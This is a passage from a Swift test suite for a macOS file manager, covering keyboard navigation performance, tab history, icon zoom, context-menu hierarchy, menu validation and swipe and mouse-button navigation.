                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: "\u{F701}",
                charactersIgnoringModifiers: "\u{F701}",
                isARepeat: false,
                keyCode: 125
            )
        )

        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        listView.setEntries(entries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        listView.selectURLs([entries[2_500].url])

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        colView.setEntries(entries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        colView.selectURLs([entries[2_500].url])

        let iconsView = FileIconsView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        iconsView.setEntries(entries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        iconsView.selectURLs([entries[2_500].url])

        let iterations = 500
        let clock = ContinuousClock()

        // Legacy baseline: rebuild temporary entry array and scan for current row on every arrow keypress
        let legacyMatcher = TypeAheadMatcher()
        let selectedRow = 2_500
        var baselineMatches = 0
        let baselineElapsed = clock.measure {
            for _ in 0..<iterations {
                let rowToEntry: [(rowIndex: Int, entry: FileEntry)] = entries.enumerated().compactMap { idx, entry in
                    (idx, entry)
                }
                let currentEntryIdx = rowToEntry.firstIndex(where: { $0.rowIndex == selectedRow })
                if legacyMatcher.feed(event: downArrow, entries: rowToEntry.map(\.entry), currentIndex: currentEntryIdx) != nil {
                    baselineMatches += 1
                }
            }
        }
        #expect(baselineMatches == 0)

        var listHandled = 0
        let listElapsed = clock.measure {
            for _ in 0..<iterations {
                if listView.handleKeyEventForTesting(downArrow) {
                    listHandled += 1
                }
            }
        }
        #expect(listHandled == 0)

        var colsHandled = 0
        let colsElapsed = clock.measure {
            for _ in 0..<iterations {
                if colView.handleKeyEventForTesting(downArrow) {
                    colsHandled += 1
                }
            }
        }
        #expect(colsHandled == 0)

        var iconsHandled = 0
        let iconsElapsed = clock.measure {
            for _ in 0..<iterations {
                if iconsView.handleKeyEventForTesting(downArrow) {
                    iconsHandled += 1
                }
            }
        }
        #expect(iconsHandled == 0)

        #expect(listElapsed < baselineElapsed, "FileListView (\(listElapsed)) should be faster than baseline (\(baselineElapsed))")
        #expect(colsElapsed < baselineElapsed, "FileColumnsView (\(colsElapsed)) should be faster than baseline (\(baselineElapsed))")
        #expect(iconsElapsed < baselineElapsed, "FileIconsView (\(iconsElapsed)) should be faster than baseline (\(baselineElapsed))")
        #expect(listElapsed < .seconds(1))
        #expect(colsElapsed < .seconds(1))
        #expect(iconsElapsed < .seconds(1))
    }

    @MainActor
    @Test("AppState records closed tabs for reopenLastClosedTab and cycles next/previous tabs")
    func tabsReopenClosedAndCycleNavigation() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let dir1 = dir.appendingPathComponent("One", isDirectory: true)
        let dir2 = dir.appendingPathComponent("Two", isDirectory: true)
        let dir3 = dir.appendingPathComponent("Three", isDirectory: true)
        try FileManager.default.createDirectory(at: dir1, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: dir2, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: dir3, withIntermediateDirectories: true)

        let isolatedState = AppState(
            settingsURL: dir.appendingPathComponent("settings.json"),
            initialSettings: UserSettings(),
            monitorVolumes: false
        )
        let t1 = isolatedState.addTab(url: dir1)
        let t2 = isolatedState.addTab(url: dir2)
        let t3 = isolatedState.addTab(url: dir3)
        #expect(isolatedState.tabs.count == 3)
        #expect(isolatedState.activeTabID == t3.id)

        isolatedState.selectNextTab()
        #expect(isolatedState.activeTabID == t1.id)
        isolatedState.selectPreviousTab()
        #expect(isolatedState.activeTabID == t3.id)
        isolatedState.selectPreviousTab()
        #expect(isolatedState.activeTabID == t2.id)

        isolatedState.closeTab(id: t2.id)
        #expect(isolatedState.tabs.count == 2)
        #expect(isolatedState.closedTabs.count == 1)

        let reopened = isolatedState.reopenLastClosedTab()
        #expect(reopened != nil)
        #expect(isolatedState.tabs.count == 3)
        #expect(isolatedState.activeTab?.panes.first?.currentURL.standardizedFileURL.path == dir2.standardizedFileURL.path)
        #expect(isolatedState.closedTabs.isEmpty)
    }

    @MainActor
    @Test("FileIconsView supports zoom scaling bounds and FileColumnsView tracks subcolumn target directory")
    func iconViewZoomAndColumnsActiveTargetDir() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let iconsView = FileIconsView(frame: NSRect(x: 0, y: 0, width: 400, height: 300))
        let baseSize = iconsView.currentItemSize
        #expect(iconsView.iconScaleLevel == 0)
        #expect(iconsView.zoomIn() == true)
        #expect(iconsView.iconScaleLevel == 1)
        #expect(iconsView.currentItemSize.width > baseSize.width)

        for _ in 0..<10 { _ = iconsView.zoomIn() }
        #expect(iconsView.iconScaleLevel == 4)
        #expect(iconsView.zoomIn() == false)

        iconsView.resetZoom()
        #expect(iconsView.iconScaleLevel == 0)
        #expect(iconsView.currentItemSize == baseSize)

        for _ in 0..<10 { _ = iconsView.zoomOut() }
        #expect(iconsView.iconScaleLevel == -2)
        #expect(iconsView.currentItemSize.width < baseSize.width)

        // FileColumnsView activeColumnDirectoryURL resolves subcolumn directory
        let sub = dir.appendingPathComponent("SubFolder", isDirectory: true)
        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)
        let leaf = sub.appendingPathComponent("leaf.txt")
        try Data("x".utf8).write(to: leaf)

        let cols = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        cols.currentDirectory = dir
        let rootEntries = FileService.loadEntries(at: dir, showHidden: false, sortKey: .name, ascending: true)
        cols.setEntries(rootEntries)
        cols.selectURLs([sub])
        await cols.waitForPendingColumnLoads()
        #expect(cols.columnWidths.count >= 2)
        cols.simulateClickSelection(inColumn: 1, row: 0, modifiers: [])
        #expect(cols.activeColumnDepth == 1)
        #expect(cols.activeColumnDirectoryURL?.standardizedFileURL.path == sub.standardizedFileURL.path)

        cols.cutPaths = [leaf.standardizedFileURL.path]
        #expect(cols.cutPaths.contains(leaf.standardizedFileURL.path))
    }

    @MainActor
    @Test("FileContextMenu and AppDelegate.validateMenuItem cover multi-select, package, original, trash, and dynamic Undo titles")
    func contextMenuAndMenuValidationCoverage() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let origSettings = AppState.shared.settings
        defer {
            AppState.shared.updateSettings { $0 = origSettings }
        }

        let f1 = dir.appendingPathComponent("a.txt")
        let f2 = dir.appendingPathComponent("b.txt")
        let pkgApp = dir.appendingPathComponent("Demo.app", isDirectory: true)
        let sym = dir.appendingPathComponent("alias-a.txt")
        try Data("a".utf8).write(to: f1)
        try Data("b".utf8).write(to: f2)
        try FileManager.default.createDirectory(at: pkgApp, withIntermediateDirectories: true)
        try FileManager.default.createSymbolicLink(at: sym, withDestinationURL: f1)

        let e1 = FileService.makeEntry(for: f1)
        let e2 = FileService.makeEntry(for: f2)
        let pkgEntry = FileEntry(url: pkgApp, name: "Demo.app", isDirectory: true, isPackage: true)
        let symEntry = FileService.makeEntry(for: sym)

        let openWithTitle = GotooL10n.text("contextMenu.openWith", defaultValue: "Open With")
        let moreActionsTitle = GotooL10n.text("contextMenu.moreActions", defaultValue: "More Actions")
        let menuBuilder = FileContextMenu()
        let multiMenu = menuBuilder.buildMenu(for: [e1, e2], directory: dir, hasClipboard: false, hasOtherPane: false)
        let multiTitles = multiMenu.items.map(\.title)
        #expect(multiTitles.contains(String(format: GotooL10n.text("contextMenu.openMultiple", defaultValue: "Open %lld Items"), Int64(2))))
        #expect(multiTitles.contains(openWithTitle))
        #expect(multiTitles.contains(GotooL10n.text("contextMenu.batchRename", defaultValue: "Batch Rename…")))
        #expect(multiTitles.contains(String(format: GotooL10n.text("contextMenu.showMultipleInfo", defaultValue: "Get Info (%lld Items)"), Int64(2))))
        #expect(multiTitles.contains(GotooL10n.text("contextMenu.share", defaultValue: "Share…")))
        #expect(multiTitles.contains(GotooL10n.text("contextMenu.quickActions", defaultValue: "Quick Actions")))
        if let moreSub = multiMenu.items.first(where: { $0.title == moreActionsTitle })?.submenu {
            let moreTitles = moreSub.items.map(\.title)
            #expect(moreTitles.contains(GotooL10n.text("contextMenu.copyTo", defaultValue: "Copy To…")))
            #expect(!moreTitles.contains(GotooL10n.text("contextMenu.share", defaultValue: "Share…")))
        } else {
            Issue.record("Expected More Actions submenu for multi-file selection")
        }
        if let openWithSub = multiMenu.items.first(where: { $0.title == openWithTitle })?.submenu {
            openWithSub.delegate?.menuNeedsUpdate?(openWithSub)
            #expect(openWithSub.items.contains { $0.title == GotooL10n.text("contextMenu.otherAppEllipsis", defaultValue: "Other…") })
        } else {
            Issue.record("Expected Open With submenu for multi-file selection")
        }

        let pkgMenu = menuBuilder.buildMenu(for: [pkgEntry], directory: dir, hasClipboard: false, hasOtherPane: false)
        #expect(pkgMenu.items.contains { $0.title == GotooL10n.text("contextMenu.showPackageContents", defaultValue: "Show Package Contents") })

        let symMenu = menuBuilder.buildMenu(for: [symEntry], directory: dir, hasClipboard: false, hasOtherPane: false)
        #expect(symMenu.items.contains { $0.title == GotooL10n.text("contextMenu.showOriginal", defaultValue: "Show Original") })

        let trashDirMenu = menuBuilder.buildMenu(for: [], directory: FileService.defaultTrashURL(), hasClipboard: false, hasOtherPane: false)
        #expect(trashDirMenu.items.contains { $0.title == GotooL10n.text("contextMenu.emptyTrash", defaultValue: "Empty Trash…") })

        let sidebar = SidebarView(frame: NSRect(x: 0, y: 0, width: 220, height: 300))
        sidebar.setNodes([
            SidebarNode(
                id: "sec-loc", kind: .section, title: "位置",
                children: [
                    SidebarNode(id: "trash-node", kind: .trash, title: "废纸篓", iconName: "trash", path: FileService.defaultTrashURL().path)
                ])
        ])
        sidebar.layoutSubtreeIfNeeded()
        // Validate AppDelegate.validateMenuItem states and dynamic titles
        let appDelegate = AppDelegate()
        let mainMenu = appDelegate.buildMainMenuForTesting()
        let fileMenu = mainMenu.items[safe: 1]?.submenu
        let editMenu = mainMenu.items[safe: 2]?.submenu
        let viewMenu = mainMenu.items[safe: 3]?.submenu

        let undoItem = editMenu?.items.first { $0.action == NSSelectorFromString("smartUndo") }
        let copyItem = editMenu?.items.first { $0.action == NSSelectorFromString("smartCopy") }
        let infoItem = fileMenu?.items.first { $0.action == NSSelectorFromString("showInfo") }
        let origItem = fileMenu?.items.first { $0.action == NSSelectorFromString("showOriginal") }
        let zoomInItem = viewMenu?.items.first { $0.action == NSSelectorFromString("zoomInIcons") }

        #expect(undoItem != nil && copyItem != nil && infoItem != nil && origItem != nil && zoomInItem != nil)

        // Ensure an active pane with no selection
        let prevTab = AppState.shared.activeTab
        let testTab = AppState.shared.addTab(url: dir)
        defer {
            if AppState.shared.tabs.count > 1 {
                AppState.shared.closeTab(id: testTab.id, force: true)
            }
            if let prevTab {
                AppState.shared.selectTab(id: prevTab.id)
            }
        }
        AppState.shared.updatePane(id: testTab.panes[0].id) { p in
            p.viewMode = .icons
            p.entries = [e1, e2, symEntry]
            p.selection = []
        }

        if let copyItem {
            #expect(appDelegate.validateMenuItem(copyItem) == false)
        }
        if let zoomInItem {
            #expect(appDelegate.validateMenuItem(zoomInItem) == true)
        }

        AppState.shared.updatePane(id: testTab.panes[0].id) { p in
            p.viewMode = .list
            p.selection = [e1.url, e2.url]
        }
        if let copyItem {
            #expect(appDelegate.validateMenuItem(copyItem) == true)
        }
        if let zoomInItem {
            #expect(appDelegate.validateMenuItem(zoomInItem) == false)
        }
        if let infoItem {
            #expect(appDelegate.validateMenuItem(infoItem) == true)
            let expectedInfoTitle = String(
                format: GotooL10n.text("menu.file.getInfoMultiple", defaultValue: "Get Info (%d Items)", comment: ""),
                2
            )
            #expect(infoItem.title == expectedInfoTitle)
        }

        AppState.shared.updatePane(id: testTab.panes[0].id) { p in
            p.selection = [symEntry.url]
        }
        if let origItem {
            #expect(appDelegate.validateMenuItem(origItem) == true)
        }

        // Dynamic undo title
        let renamedURL = dir.appendingPathComponent("a-renamed.txt")
        try FileManager.default.moveItem(at: f1, to: renamedURL)
        AppState.shared.undoService.record(.renames([(f1, renamedURL)], label: "重命名 a.txt"))
        defer { _ = AppState.shared.undoService.undo() }
        if let undoItem {
            #expect(appDelegate.validateMenuItem(undoItem) == true)
            let expectedUndoTitle = String(
                format: GotooL10n.text("menu.edit.undoNamed", defaultValue: "Undo \"%@\"", comment: ""),
                "重命名 a.txt"
            )
            #expect(undoItem.title == expectedUndoTitle)
        }
    }

    @MainActor
    @Test("MainWindowController handles mouse side-buttons and trackpad swipe history navigation")
    func mouseButtonsAndSwipeHistoryNavigation() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let dirA = dir.appendingPathComponent("Alpha", isDirectory: true)
        let dirB = dir.appendingPathComponent("Beta", isDirectory: true)
        try FileManager.default.createDirectory(at: dirA, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: dirB, withIntermediateDirectories: true)

        let origSettings = AppState.shared.settings
        defer {
            AppState.shared.updateSettings { $0 = origSettings }
        }
        AppState.shared.updateSettings { s in
            s.defaultViewMode = .list
            s.rememberFolderSort = false
        }

        let wc = MainWindowController()
        wc.bootstrap()
        guard let pid = AppState.shared.activePane?.id else {
            Issue.record("Expected active pane")
            return
        }
        wc.navigatePane(pid, to: dirA, recordHistory: false)
        wc.navigatePane(pid, to: dirB, recordHistory: true)
        #expect(AppState.shared.activePane?.currentURL.standardizedFileURL.path == dirB.standardizedFileURL.path)

        // Mouse button 3 -> Back to Alpha
        #expect(wc.handleMouseButtonNavigation(buttonNumber: 3) == true)
        #expect(AppState.shared.activePane?.currentURL.standardizedFileURL.path == dirA.standardizedFileURL.path)
        // Further Back when stack empty returns false
        #expect(wc.handleMouseButtonNavigation(buttonNumber: 3) == false)

        // Mouse button 4 -> Forward to Beta
        #expect(wc.handleMouseButtonNavigation(buttonNumber: 4) == true)
        #expect(AppState.shared.activePane?.currentURL.standardizedFileURL.path == dirB.standardizedFileURL.path)

        // Trackpad swipe right (deltaX > 0) -> Back, left (deltaX < 0) -> Forward
        #expect(wc.handleSwipeNavigation(deltaX: 1.0) == true)
        #expect(AppState.shared.activePane?.currentURL.standardizedFileURL.path == dirA.standardizedFileURL.path)
        #expect(wc.handleSwipeNavigation(deltaX: -1.0) == true)
        #expect(AppState.shared.activePane?.currentURL.standardizedFileURL.path == dirB.standardizedFileURL.path)
    }

    @MainActor
    @Test("Tooltips, FileContextMenu, and WorkspacePopover expose live shortcuts and footer keyboard hints")
    func tooltipsAndDropdownMenusExposeLiveShortcuts() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fileURL = dir.appendingPathComponent("note.txt")
        try Data("hi".utf8).write(to: fileURL)
        let entry = FileService.makeEntry(for: fileURL)

        #expect(GotooTooltipController.tooltipText("打开", action: .openSelected) == "打开 (⌘O)")

        let contextMenu = FileContextMenu().buildMenu(for: [entry], directory: dir, hasClipboard: false, hasOtherPane: false)
        let openItem = contextMenu.items.first { $0.title == GotooL10n.text("contextMenu.open", defaultValue: "Open") }
        let renameItem = contextMenu.items.first { $0.title == GotooL10n.text("contextMenu.rename", defaultValue: "Rename") }
        let copyItem = contextMenu.items.first { $0.title == GotooL10n.text("contextMenu.copy", defaultValue: "Copy") }
        let cutItem = contextMenu.items.first { $0.title == GotooL10n.text("contextMenu.cut", defaultValue: "Cut") }
        let infoItem = contextMenu.items.first { $0.title == GotooL10n.text("contextMenu.showInfo", defaultValue: "Get Info") }
        let trashItem = contextMenu.items.first { $0.title == GotooL10n.text("contextMenu.moveToTrash", defaultValue: "Move to Trash") }

        #expect(openItem?.keyEquivalent == "o" && openItem?.keyEquivalentModifierMask.contains(.command) == true)
        #expect(renameItem?.keyEquivalent == "\r")
        #expect(copyItem?.keyEquivalent == "c" && copyItem?.keyEquivalentModifierMask.contains(.command) == true)
        #expect(cutItem?.keyEquivalent == "x" && cutItem?.keyEquivalentModifierMask.contains(.command) == true)
        #expect(infoItem?.keyEquivalent == "i" && infoItem?.keyEquivalentModifierMask.contains(.command) == true)
        #expect(trashItem?.keyEquivalent == "\u{8}" && trashItem?.keyEquivalentModifierMask.contains(.command) == true)

        let emptyTrashMenu = FileContextMenu().buildMenu(for: [], directory: FileService.defaultTrashURL(), hasClipboard: false, hasOtherPane: false)
        let emptyItem = emptyTrashMenu.items.first { $0.title == GotooL10n.text("contextMenu.emptyTrash", defaultValue: "Empty Trash…") }
        #expect(emptyItem?.keyEquivalent == "\u{8}" && emptyItem?.keyEquivalentModifierMask == [.command, .shift])

        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1200, height: 40))
        toolbar.layoutSubtreeIfNeeded()
        let buttons = toolbar.subviews.compactMap { $0 as? IconToolButton }
        #expect(buttons.contains { ($0.toolTip ?? "").contains("⌘D") })
        #expect(buttons.contains { ($0.toolTip ?? "").contains("⇧⌘S") })
        #expect(buttons.contains { ($0.toolTip ?? "").contains("⇧⌘P") })

        let pop = WorkspacePopoverController()
        pop.reloadData()
        #expect(pop.hasFooterHintsVisible == true)
        #expect(pop.keyboardHintText.contains("↑↓"))
        #expect(pop.keyboardHintText.contains("↵"))
        #expect(pop.keyboardHintText.contains("⌘S"))
    }

    @MainActor
    @Test("FileContextMenu curates top-level hierarchy, Option-key alternates, submenus, and Sort menu")
    func fileContextMenuHierarchyAlternatesAndSortSubmenu() throws {
        func assertCleanSeparators(_ menu: NSMenu) {
            #expect(menu.items.first?.isSeparatorItem != true)
            #expect(menu.items.last?.isSeparatorItem != true)
            for idx in 1..<menu.items.count {
                #expect(!(menu.items[idx].isSeparatorItem && menu.items[idx - 1].isSeparatorItem))
            }
            for item in menu.items {
                if let sub = item.submenu {
                    assertCleanSeparators(sub)
                }
            }
        }

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let origSettings = AppState.shared.settings
        defer {
            AppState.shared.updateSettings { $0 = origSettings }
        }
        AppState.shared.updateSettings { $0.customShortcuts = [:] }

        let fileURL = dir.appendingPathComponent("report.txt")
        let zipURL = dir.appendingPathComponent("bundle.zip")
        try Data("hello".utf8).write(to: fileURL)
        try Data("zip".utf8).write(to: zipURL)
        let fileEntry = FileService.makeEntry(for: fileURL)
        let zipEntry = FileService.makeEntry(for: zipURL)

        let menuBuilder = FileContextMenu()

        // 1. Single local file menu hierarchy & Option-key alternate
        let singleMenu = menuBuilder.buildMenu(for: [fileEntry], directory: dir, hasClipboard: false, hasOtherPane: false)
        assertCleanSeparators(singleMenu)
        let singleNonSep = singleMenu.items.filter { !$0.isSeparatorItem && $0.view == nil }
        #expect(singleNonSep.count <= 16)

        let openTitle = GotooL10n.text("contextMenu.open", defaultValue: "Open")
        let quickLookTitle = GotooL10n.text("contextMenu.quickLook", defaultValue: "Quick Look")
        let openWithTitle = GotooL10n.text("contextMenu.openWith", defaultValue: "Open With")
        let renameTitle = GotooL10n.text("contextMenu.rename", defaultValue: "Rename")
        let copyTitle = GotooL10n.text("contextMenu.copy", defaultValue: "Copy")
        let cutTitle = GotooL10n.text("contextMenu.cut", defaultValue: "Cut")
        let duplicateTitle = GotooL10n.text("contextMenu.duplicate", defaultValue: "Duplicate")
        let showInfoTitle = GotooL10n.text("contextMenu.showInfo", defaultValue: "Get Info")
        let moveToTrashTitle = GotooL10n.text("contextMenu.moveToTrash", defaultValue: "Move to Trash")
        let deleteImmediatelyTitle = GotooL10n.text("contextMenu.deleteImmediately", defaultValue: "Delete Immediately…")
        let devToolsTitle = GotooL10n.text("contextMenu.developerTools", defaultValue: "Developer Tools")
        let archiveTitle = GotooL10n.text("contextMenu.archive", defaultValue: "Archive & Compress")
        let moreActionsTitle = GotooL10n.text("contextMenu.moreActions", defaultValue: "More Actions")

        let singleTitles = singleNonSep.map(\.title)
        #expect(!singleTitles.contains(GotooL10n.text("contextMenu.batchRename", defaultValue: "Batch Rename…")))
        let expectedCoreOrder = [openTitle, quickLookTitle, openWithTitle, renameTitle, copyTitle, cutTitle, duplicateTitle, showInfoTitle, moveToTrashTitle]
        let coreIndices = expectedCoreOrder.compactMap { singleTitles.firstIndex(of: $0) }
        #expect(coreIndices.count == expectedCoreOrder.count)
        #expect(coreIndices == coreIndices.sorted())

        let devIdx = try #require(singleTitles.firstIndex(of: devToolsTitle))
        #expect(try #require(singleTitles.firstIndex(of: openTitle)) < devIdx)
        #expect(try #require(singleTitles.firstIndex(of: quickLookTitle)) < devIdx)
        #expect(try #require(singleTitles.firstIndex(of: openWithTitle)) < devIdx)

        let trashIdx = try #require(singleMenu.items.firstIndex { $0.title == moveToTrashTitle })
        let deleteIdx = try #require(singleMenu.items.firstIndex { $0.title == deleteImmediatelyTitle })
        #expect(deleteIdx == trashIdx + 1)
        let trashItem = singleMenu.items[trashIdx]
        let deleteItem = singleMenu.items[deleteIdx]
        #expect(deleteItem.isAlternate == true)
        #expect(deleteItem.keyEquivalent == trashItem.keyEquivalent)
        #expect(deleteItem.keyEquivalentModifierMask == trashItem.keyEquivalentModifierMask.union(.option))

        let devSub = try #require(singleMenu.items.first { $0.title == devToolsTitle }?.submenu)
        let devTitles = devSub.items.map(\.title)
        #expect(devTitles.contains(GotooL10n.text("contextMenu.openEnclosingInTerminal", defaultValue: "Open Enclosing Folder in Terminal")))
        #expect(devTitles.contains(GotooL10n.text("contextMenu.openInEditor", defaultValue: "Open in Editor")))

        let archiveSub = try #require(singleMenu.items.first { $0.title == archiveTitle }?.submenu)
        #expect(archiveSub.items.contains { $0.title == GotooL10n.text("contextMenu.compressToZip", defaultValue: "Compress to ZIP") })
        #expect(archiveSub.items.contains { $0.title == GotooL10n.text("contextMenu.compressOptions", defaultValue: "Compression Options…") })

        let copyToOtherTitle = GotooL10n.text("contextMenu.copyToOtherPane", defaultValue: "Copy to Other Pane")
        let moveToOtherTitle = GotooL10n.text("contextMenu.moveToOtherPane", defaultValue: "Move to Other Pane")
        let moreSubNoOther = try #require(singleMenu.items.first { $0.title == moreActionsTitle }?.submenu)
        let moreTitlesNoOther = moreSubNoOther.items.map(\.title)
        #expect(moreTitlesNoOther.contains(GotooL10n.text("contextMenu.copyTo", defaultValue: "Copy To…")))
        #expect(moreTitlesNoOther.contains(GotooL10n.text("contextMenu.moveTo", defaultValue: "Move To…")))
        #expect(moreTitlesNoOther.contains(GotooL10n.text("contextMenu.addToStash", defaultValue: "Add to File Stash")))
        #expect(moreTitlesNoOther.contains(GotooL10n.text("contextMenu.calcHash", defaultValue: "Calculate Hash (MD5 / SHA / CRC32)…")))
        #expect(!moreTitlesNoOther.contains(copyToOtherTitle))
        #expect(!moreTitlesNoOther.contains(moveToOtherTitle))

        let singleWithOtherPane = menuBuilder.buildMenu(for: [fileEntry], directory: dir, hasClipboard: false, hasOtherPane: true)
        let moreSubWithOther = try #require(singleWithOtherPane.items.first { $0.title == moreActionsTitle }?.submenu)
        let moreTitlesWithOther = moreSubWithOther.items.map(\.title)
        #expect(moreTitlesWithOther.contains(copyToOtherTitle))
        #expect(moreTitlesWithOther.contains(moveToOtherTitle))

        // 2. Archive file exposes extract actions inside Archive & Compress
        let zipMenu = menuBuilder.buildMenu(for: [zipEntry], directory: dir, hasClipboard: false, hasOtherPane: false)
        assertCleanSeparators(zipMenu)
        let zipArchiveSub = try #require(zipMenu.items.first { $0.title == archiveTitle }?.submenu)
        let zipArchiveTitles = zipArchiveSub.items.map(\.title)
        #expect(zipArchiveTitles.contains(GotooL10n.text("contextMenu.browseArchive", defaultValue: "Browse Archive Contents…")))
        #expect(zipArchiveTitles.contains(GotooL10n.text("contextMenu.extractHere", defaultValue: "Extract Here")))
        #expect(zipArchiveTitles.contains(GotooL10n.text("contextMenu.archiveExtractToFolder", defaultValue: "Extract to Folder…")))

        // 3. Option-key alternate respects custom shortcuts
        AppState.shared.updateSettings { s in
            s.customShortcuts[ShortcutActionID.moveToTrash.rawValue] = KeyBinding(key: "k", modifiers: [.command])
            s.customShortcuts[ShortcutActionID.deleteDirectly.rawValue] = KeyBinding(key: "k", modifiers: [.command, .option])
        }
        let customPairedMenu = menuBuilder.buildMenu(for: [fileEntry], directory: dir, hasClipboard: false, hasOtherPane: false)
        let customPairedDelete = try #require(customPairedMenu.items.first { $0.title == deleteImmediatelyTitle })
        #expect(customPairedDelete.isAlternate == true)
        #expect(customPairedDelete.keyEquivalent == "k")
        #expect(customPairedDelete.keyEquivalentModifierMask == [.command, .option])

        AppState.shared.updateSettings { s in
            s.customShortcuts[ShortcutActionID.deleteDirectly.rawValue] = KeyBinding(key: "x", modifiers: [.command, .shift])
        }
        let customUnpairedMenu = menuBuilder.buildMenu(for: [fileEntry], directory: dir, hasClipboard: false, hasOtherPane: false)
        let customUnpairedDelete = try #require(customUnpairedMenu.items.first { $0.title == deleteImmediatelyTitle })
        #expect(customUnpairedDelete.isAlternate == false)
        #expect(customUnpairedDelete.keyEquivalent == "x")
        #expect(customUnpairedDelete.keyEquivalentModifierMask == [.command, .shift])

        AppState.shared.updateSettings { $0.customShortcuts = [:] }

        // 4. Empty-directory background menu & trimmed Sort submenu
        let bgMenu = menuBuilder.buildMenu(for: [], directory: dir, hasClipboard: false, hasOtherPane: false)
        assertCleanSeparators(bgMenu)
        let bgNonSep = bgMenu.items.filter { !$0.isSeparatorItem }
        #expect(bgNonSep.count <= 10)
        let aiOrganizeTitle = GotooL10n.text("contextMenu.aiOrganizeCurrent", defaultValue: "AI Organize Current Folder…")
        let aiDedupeTitle = GotooL10n.text("contextMenu.aiDedupeStudio", defaultValue: "Visual & Byte Dedupe Studio…")
        let aiIndexTitle = GotooL10n.text("contextMenu.aiIndexCurrentFolder", defaultValue: "Update Semantic Index for Current Folder")
        let openCurrentTermTitle = GotooL10n.text("contextMenu.openCurrentInTerminal", defaultValue: "Open Current Folder in Terminal")
        let openCurrentEditorTitle = GotooL10n.text("contextMenu.openCurrentInEditor", defaultValue: "Open Current Folder in Editor")
        let bgTitles = bgNonSep.map(\.title)
        #expect(!bgTitles.contains(aiOrganizeTitle))
        #expect(!bgTitles.contains(aiDedupeTitle))
        #expect(!bgTitles.contains(aiIndexTitle))
        #expect(!bgTitles.contains(openCurrentTermTitle))
        #expect(!bgTitles.contains(openCurrentEditorTitle))

        let bgDevSub = try #require(bgMenu.items.first { $0.title == devToolsTitle }?.submenu)
        let bgDevTitles = bgDevSub.items.map(\.title)
        #expect(bgDevTitles.contains(openCurrentTermTitle))
        #expect(bgDevTitles.contains(openCurrentEditorTitle))

        let bgAISub = try #require(bgMenu.items.first { $0.title == GotooL10n.text("contextMenu.aiSmart", defaultValue: "AI Intelligence") }?.submenu)
        let bgAITitles = bgAISub.items.map(\.title)
        #expect(bgAITitles.contains(aiOrganizeTitle))
        #expect(bgAITitles.contains(aiDedupeTitle))
        #expect(bgAITitles.contains(aiIndexTitle))

        let aiPermSubTitle = GotooL10n.text("contextMenu.aiPathPermission", defaultValue: "Path AI Permission")
        let allowCloudPermTitle = GotooL10n.text("contextMenu.aiPathPermission.allowCloud", defaultValue: "Allow Cloud AI")
        let localOnlyPermTitle = GotooL10n.text("contextMenu.aiPathPermission.localOnly", defaultValue: "Local AI Only")
        let managePermTitle = GotooL10n.text("contextMenu.aiPathPermission.manage", defaultValue: "Manage All Path AI Rules…")

        let bgPermSub = try #require(bgAISub.items.first { $0.title == aiPermSubTitle }?.submenu)
        let bgPermTitles = bgPermSub.items.map(\.title)
        #expect(bgPermTitles.contains(allowCloudPermTitle))
        #expect(bgPermTitles.contains(localOnlyPermTitle))
        #expect(bgPermTitles.contains(managePermTitle))

        let origPathRules = AppState.shared.settings.ai.pathPermissionRules
        defer { AppState.shared.updateSettings { $0.ai.pathPermissionRules = origPathRules } }
        AppState.shared.updateSettings { $0.ai.setPathPermission(.allowCloud, forPath: dir.path) }
        let updatedBgMenu = menuBuilder.buildMenu(for: [], directory: dir, hasClipboard: false, hasOtherPane: false)
        let updatedAISub = try #require(
            updatedBgMenu.items.first { $0.title == GotooL10n.text("contextMenu.aiSmart", defaultValue: "AI Intelligence") }?.submenu)
        let updatedPermSub = try #require(updatedAISub.items.first { $0.title == aiPermSubTitle }?.submenu)
        let checkedAllowCloud = try #require(updatedPermSub.items.first { $0.title == allowCloudPermTitle })
        #expect(checkedAllowCloud.state == .on)

        let sortSub = try #require(bgMenu.items.first { $0.title == GotooL10n.text("contextMenu.sortBy", defaultValue: "Sort By") }?.submenu)
        let primarySortTitles = sortSub.items.prefix(4).map(\.title)
        #expect(
            primarySortTitles == [
                SortKey.name.localizedTitle,
                SortKey.kind.localizedTitle,
                SortKey.date.localizedTitle,
                SortKey.size.localizedTitle,
            ]
        )

        let moreSortSub = try #require(
            sortSub.items.first { $0.title == GotooL10n.text("contextMenu.moreSortOptions", defaultValue: "More Sort Options") }?.submenu)
        let moreSortTitles = moreSortSub.items.filter { !$0.isSeparatorItem }.map(\.title)
        #expect(moreSortTitles.contains(SortKey.fileExtension.localizedTitle))
        #expect(moreSortTitles.contains(SortKey.sizeOnDisk.localizedTitle))
        #expect(moreSortTitles.contains(SortKey.created.localizedTitle))
        #expect(moreSortTitles.contains(SortKey.dateAdded.localizedTitle))
        #expect(moreSortTitles.contains(SortKey.tag.localizedTitle))
        #expect(moreSortTitles.contains(GotooL10n.text("contextMenu.rememberFolderSort", defaultValue: "Remember Sort per Folder")))
        #expect(moreSortTitles.contains(GotooL10n.text("contextMenu.saveSortAsDefault", defaultValue: "Set Current Sort as Global Default")))
        #expect(moreSortTitles.contains(GotooL10n.text("contextMenu.resetFolderSort", defaultValue: "Reset Folder to Default Sort")))
    }

    @MainActor
    @Test("FileContextMenu exposes Open With and Open in Editor for remote and cloud files")
